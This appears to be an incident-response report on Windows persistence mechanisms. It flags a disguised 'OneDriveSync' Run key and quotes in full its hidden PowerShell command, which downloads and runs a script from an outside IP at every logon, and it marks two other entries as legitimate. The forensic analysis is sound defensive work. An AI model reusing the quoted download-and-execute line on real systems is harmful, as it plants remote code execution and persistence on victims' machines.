## Persistence Analysis Results

I found **3 persistence mechanisms**, including **1 highly malicious entry**:

### **HIGH SEVERITY** ⚠️

**OneDriveSync** (Run Key)
- **Location:** `HKLM\Microsoft\Windows\CurrentVersion\Run`
- **Command:** `powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.147/s.ps1')"`
- **Last Write:** 2026-03-14 22:58:03
- **Assessment:** **MALICIOUS** — This is a classic remote code execution (RCE) pattern:
  - Uses PowerShell with `-nop` (no profile) and `-w hidden` (hidden window) to hide execution
  - `IEX` (Invoke-Expression) downloads and executes a script from an external IP
  - Masquerades as a legitimate OneDrive process
  - The external IP 198.51.100.147 is not a known Microsoft address
  - Executes every time the user logs on

### LEGITIMATE

**SecurityHealth** (Run Key)
- **Location:** `HKLM\Microsoft\Windows\CurrentVersion\Run`
- **Command:** `%windir%\system32\SecurityHealthSystray.exe`
- **Last Write:** 2026-03-14 22:58:03
- **Assessment:** Legitimate Windows Defender Security Health tray icon

**MicrosoftEdgeUpdateTaskMachineCore** (Scheduled Task)
- **Location:** `Windows\System32\Tasks\MicrosoftEdgeUpdateTaskMachineCore`
- **Assessment:** Legitimate Microsoft Edge auto-update task

### Note
The scan was unable to fully examine the SYSTEM hive for services and user NTUSER.DAT for per-user Run keys, but the malicious OneDriveSync entry in the machine-wide Run key is the critical finding — it provides persistence with C2 callback every logon.